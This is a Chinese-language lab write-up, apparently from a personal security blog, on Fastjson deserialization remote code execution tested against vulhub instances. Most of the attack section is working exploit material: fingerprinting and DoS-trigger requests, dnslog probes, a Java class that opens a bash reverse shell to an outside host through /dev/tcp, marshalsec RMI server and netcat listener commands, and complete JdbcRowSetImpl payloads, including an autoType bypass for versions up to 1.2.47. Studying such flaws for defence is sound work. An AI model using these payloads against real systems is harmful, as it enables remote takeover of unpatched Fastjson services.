---
title: Fastjson RCE漏洞
published: 2025-04-20T10:06:35+08:00
category: 网络安全
tags:
  - Java安全
  - 漏洞分析
draft: false
publish: true
---

## Fastjson漏洞

### 判断是否使用Fastjson

本次测试以vulhub提供的版本1.2.24和1.2.45为例

1. 单`{`报错

   ```javascript
   POST / HTTP/1.1
   Host: 192.168.200.130:8090
   Content-Type: application/json
   Content-Length: 385
   
   \u007B
   ```

   在1.2.24版本，使用非闭合的`{`会导致500报错

   ```javascript
   HTTP/1.1 500
   Content-Type: application/json
   Date: Sun, 20 Apr 2025 14:01:08 GMT
   Connection: close
   Content-Length: 161
   
   {
     "timestamp": 1745157668563,
     "status": 500,
     "error": "Internal Server Error",
     "message": "syntax error, expect {, actual error, pos 0",
     "path": "/"
   }
   ```

   在1.2.45版本会有Fastjson版本号

   ```javascript
   HTTP/1.1 400
   Content-Type: application/json
   Date: Sun, 20 Apr 2025 14:02:30 GMT
   Connection: close
   Content-Length: 320
   
   {
     "timestamp": 1745157750630,
     "status": 400,
     "error": "Bad Request",
     "message": "JSON parse error: syntax error, expect {, actual error, pos 0, fastjson-version 1.2.45; nested exception is com.alibaba.fastjson.JSONException: syntax error, expect {, actual error, pos 0, fastjson-version 1.2.45",
     "path": "/"
   }
   ```

2. 使用DOS模式

   - 原理：Fastjson < 1.2.60 在取不到值的时候会填充 `\u001a` 。
   - 在请求体中写入`{"a":"\x`，会导致触发DOS，响应时间会远长于正常响应。我这边测试正常情况下是5ms响应，在触发DOS的情况下是950ms，接近1s。

   ```javascript
   POST / HTTP/1.1
   Host: 192.168.200.130:8090
   Content-Type: application/json
   Content-Length: 385
   
   {"a":"\x
   ```

   ![响应时间接近1s](https://image.icewindy.cn/2025/04/8cea939eea197ae6abd087990cdf2c5a.png)

3. dnslog回显

   我这边测试的时候发现，用dnslog回显的时候，需要将数据包内字符串转换为unicode编码才可以正常回显。dnslog分为三种payload，1.2.67版本前后版本和畸形的。

   - 1.2.67版本前

     ```json
     {"test":{"@type":"java.net.Inet4Address","val":"dnslog"}}
     ```

     ```javascript
     POST / HTTP/1.1
     Host: 192.168.200.130:8090
     Content-Type: application/json
     Content-Length: 385
     
     {"test":{"\u0040\u0074\u0079\u0070\u0065":"\u006A\u0061\u0076\u0061\u002E\u006E\u0065\u0074\u002E\u0049\u006E\u0065\u0074\u0034\u0041\u0064\u0064\u0072\u0065\u0073\u0073","\u0076\u0061\u006C":"\u0065\u0038\u0030\u0039\u0039\u0062\u0034\u0038\u0030\u0035\u0038\u0032\u0039\u0064\u0062\u0030\u002E\u0067\u006F\u0062\u0079\u0067\u006F\u002E\u006E\u0065\u0074"}}
     ```

     ![image-20250420222133446](https://image.icewindy.cn/2025/04/91ce6992b1f7b40f46cfd68616d2db15.png)

   - 1.2.67版本后

     ```json
     {"@type":"java.net.Inet4Address","val":"dnslog"}
     {"@type":"java.net.Inet6Address","val":"dnslog"}
     ```

   - 畸形

     ```json
     {"@type":"java.net.InetSocketAddress"{"address":,"val":"dnslog"}}
     ```

### 探测Fastjson版本

```json
{
	"@type": "java.lang.AutoCloseable"
```

如果依然为500报错，可以尝试对`@type`进行unicode编码。

### RCE方法

需要准备的内容：

- JDK8
- [marshalsec](https://github.com/mbechler/marshalsec)工具(需要自行使用Maven编译`mvn clean package -DskipTests`)
- IDEA（或其他Java IDE）

**编写远程类：**

```java
// Getshell.java
import java.lang.Runtime;
import java.lang.Process;

public class Getshell {
    static {
        try {
            Runtime rt = Runtime.getRuntime();
            String[] commands = {"bash", "-c", "bash -i>& /dev/tcp/192.168.200.132/2333 0>&1"};
            Process pc = rt.exec(commands);
            pc.waitFor();
        } catch (Exception e) {
            // do nothing
        }
    }
}
```

编译Getshell.java(`javac GetShell.java`)得到Getshell.class。在Getshell.class的目录下启动一个Web服务器，并启动一个RMI服务器加载远程类`Getshell.class`

```bash
python -m http.server

java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.RMIRefServer http://192.168.200.132:8000/#Getshell 9999
```

再启动netcat监听9999端口

```bash
nc -nvlp 2333
```

#### 1.2.24版本GetShell

发送payload

```javascript
POST / HTTP/1.1
Host: 192.168.200.130:8090
Content-Type: application/json
Content-Length: 385

{
   "a":{
       "@type":"com.sun.rowset.JdbcRowSetImpl",
       "dataSourceName":"rmi://192.168.200.132:9999/Getshell",
       "autoCommit":true
    }
}
```

可以看到netcat已成功GetShell

![image-20250423204732028](https://image.icewindy.cn/2025/04/531e01281c0d167a081be2d945777243.png)

#### <=1.2.47前版本GetShell

1.2.24后版本加入了反序列化白名单，但在1.2.48前的版本可以通过构造特殊json绕过检测

```javascript
POST / HTTP/1.1
Host: 192.168.200.130:8090
Content-Type: application/json
Content-Length: 385

{
"a":{
        "@type":"java.lang.Class",
        "val":"com.sun.rowset.JdbcRowSetImpl"
    },
   "b":{
       "@type":"com.sun.rowset.JdbcRowSetImpl",
       "dataSourceName":"rmi://192.168.200.132:9999/Getshell",
       "autoCommit":true
    }
}
```

成功Getshell

![image-20250423211257839](https://image.icewindy.cn/2025/04/598600ef81228a37ebfc5f830d5c9553.png)

其他版本绕过和不出网详解可以参考[Java中Fastjson各版本漏洞对抗史与总结-先知社区](https://xz.aliyun.com/news/14309)

#### 不出网总结

主要利用`BCEL`字节码进行绕过。`com.sun.org.apache.bcel.internal.util.ClassLoader`

- Tomecat回显
- Spring echo回显
- TemlplatesImpl Class
- ibatis组件

### 漏洞原理

fastjson解析客户端发送过来的json的时候，由于AutoType功能，fastjson会通过读取`@type`的内容，尝试将json反序列化成这个对象，并且会调用这个类的setter方法。可以利用这个特性，构造出一个JSON字符串，使用`@type`指定一个可以构造恶意利用链的类，造成远程代码执行。
